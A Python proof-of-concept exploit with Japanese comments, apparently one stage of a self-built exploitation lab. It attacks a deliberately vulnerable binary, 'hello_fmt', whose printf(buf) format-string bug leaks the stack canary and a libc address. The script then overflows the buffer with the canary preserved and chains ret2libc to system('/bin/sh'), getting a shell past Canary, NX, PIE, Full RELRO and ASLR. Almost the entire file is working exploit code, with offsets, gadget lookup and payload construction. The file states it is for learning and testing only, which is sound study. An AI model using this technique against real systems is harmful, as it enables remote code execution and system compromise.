"""hello_fmt (printf(buf) の書式文字列バグ) に対する PoC（exploit_fmt.py の段階）。

対象: cc -Wall -o hello_fmt hello_fmt.c
      → Full RELRO / Stack Canary / NX / PIE、加えて ASLR(=2) も有効
      （= デフォルト防御フル。何も外していない！）

素の hello は「リークの口が無い」ために、このデフォルト防御の下では RCE に届かなかった
(exploit_default.py 参照)。hello_fmt は printf(buf) という “真のリーク口” を 1 つ持つだけ。
それだけで全部の防御が連鎖的に剥がれる:

  1) 書式文字列 %N$p で「カナリア」と「libc 上の戻りアドレス」をリーク
     - ループ(while scanf)のおかげで EOF 無しに何度でもリークできる
     - カナリアは %39$、libc 戻りは %41$（実行プロセスの /proc/<pid>/maps でベースを確認・検算）
  2) リークしたカナリアを正しい位置に埋めたままバッファオーバーフローする
     → __stack_chk_fail を回避して saved RIP を奪える
     - printf(buf) は payload を解釈し得るが、カナリア LSB=0x00 でちょうど止まるため安全
  3) saved RIP に ret2libc(system("/bin/sh")) を置く
     - libc base が分かっているので system / "/bin/sh" / pop rdi を解決できる
  4) PTY のソフト EOF(Ctrl-D)でループを抜けて発火 → fd 0 は開いたままなので対話シェル

学習・検証目的のみ。自分が管理する環境でのみ使用すること。
"""
from .common import *

from . import marker as stage_marker




BIN = "hello_fmt"
OFF_CANARY = 264          # gdb: buf -> canary
OFF_RIP = 280             # gdb: buf -> saved RIP
MAX_ATTEMPTS = 20         # ASLR 下の空白バイト回避のため試行上限を明示
# libc のベースはこの段階では /proc/<pid>/maps から取る（定数は使わない）
# 避けるバイトは common.PTY_BAD（scanf 空白 + VEOF=0x04）を使う。






def attempt(libc):
    """書式文字列で canary と libc 戻り先を漏らし ret2libc でシェル起動を試みる。"""
    master_fd, slave_fd = pty.openpty()
    set_tty_canonical(slave_fd)   # ^D を EOF として使う（raw だと read が 0 を返さない）
    p = subprocess.Popen(argv(BIN), stdin=slave_fd, stdout=slave_fd, stderr=slave_fd, close_fds=True, start_new_session=True)
    # 親は slave を持たない。持ち続けると子が死んでも master に EOF/EIO が来ず、
    # read_for が自分のタイムアウトまで待ってしまう（実測: 子の死後 180 秒 blocked）。
    os.close(slave_fd)

    try:
        # --- 1) 書式文字列でリーク（ループ中なので EOF 不要）---
        os.write(master_fd, b"%39$p.%41$p\n")
        time.sleep(0.08)
        line = read_for(master_fd, 0.25).split(b"\n")[0]
        try:
            canary_s, libcret_s = line.split(b".")
            canary = int(canary_s, 16)
            libc_ret = int(libcret_s, 16)
        except ValueError:
            return None, "leak parse"
        if canary & 0xFF != 0:            # canary の LSB は 00
            return None, "leak sanity"

        libc_addr = libc_base(p.pid)      # ゲストの libc は qemu プロセスの maps から取る
        if libc_addr is None:
            return None, "no libc base"
        # リークした戻り先が libc の内側にあること。以前は `libc_ret >> 40 == 0x7FFF` で
        # 判定していたが、0x7fff... でも 0x7f になるので**決して真にならない**死んだ検査だった
        # （スタックも libc も 0x7f 帯なので、上位バイトでは区別できない）。
        if not (0 <= libc_ret - libc_addr < 0x400000):
            return None, "leak outside libc"

        libc.address = libc_addr
        if libc.address & 0xFFF:
            return None, "base unaligned"

        rop = ROP(libc)
        pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]
        ret = rop.find_gadget(["ret"])[0]
        system = libc.sym["system"]
        binsh = next(libc.search(b"/bin/sh\x00"))

        # --- 2) 正しいカナリアを埋めたままオーバーフロー → 3) ret2libc ---
        payload = flat_arch(
            b"A" * OFF_CANARY,
            p64(canary),            # ← リークしたカナリアでそのまま埋める(検知回避)
            p64(libc.address),      # saved rbp (有効な可読アドレスにしておく)
            p64(pop_rdi), p64(binsh), p64(ret), p64(system),  # system("/bin/sh")
        )
        if any(b in PTY_BAD for b in payload):
            return None, "badchars(retry)"

        os.write(master_fd, payload + b"\n")   # トークン投入(scanf=1, printf は canary LSB=00 で停止)
        time.sleep(0.08)
        os.write(master_fd, b"\x04")           # Ctrl-D → ループ脱出 → main ret → ret2libc
        time.sleep(0.15)

        # --- 4) 対話シェルへコマンド送出（スペース可） ---
        # ${IFS} で送る（題材の echo では "MARKER${IFS}OK" のままなので偽陽性にならない）
        os.write(master_fd, f"id;hostname;echo${{IFS}}{stage_marker(5)}${{IFS}}OK\n".encode())
        time.sleep(0.1)
        out = read_for(master_fd, 0.6, stop_on=b" OK\n")

        if f"{stage_marker(5)} OK".encode() in out or b"uid=" in out:
            return (libc.address, canary, out), None
        return None, "no shell"
    finally:
        reap(p)
        os.close(master_fd)


def main():
    libc = libc_elf()
    for i in range(MAX_ATTEMPTS):
        res, err = attempt(libc)
        if res:
            base, canary, out = res
            log.success("leaked canary = %#x", canary)
            log.success("libc base     = %#x", base)
            log.success("デフォルト防御フル（Canary/NX/PIE/Full RELRO/ASLR）を破って得たシェル（try %d）:\n%s",
                        i, out.decode(errors="replace").strip())
            return True
        log.info("try %d: %s", i, err)
    # log.error は例外を投げるので、失敗はログを出して False を返す
    log.failure(f"{MAX_ATTEMPTS} 回試してシェルに届かなかった")
    return False


def run() -> bool:
    """段階を実行して成否だけを返す（CLI が RESULT 行を出す）。

    以前は main() が成功時に None を返し、run() の「None は成功」で畳んでいたため、
    **シェルを取れていなくても PASS** していた（echo 由来の marker と合わせて二重の偽陽性）。
    いまは main() が bool を返す。
    """
    return bool(main())
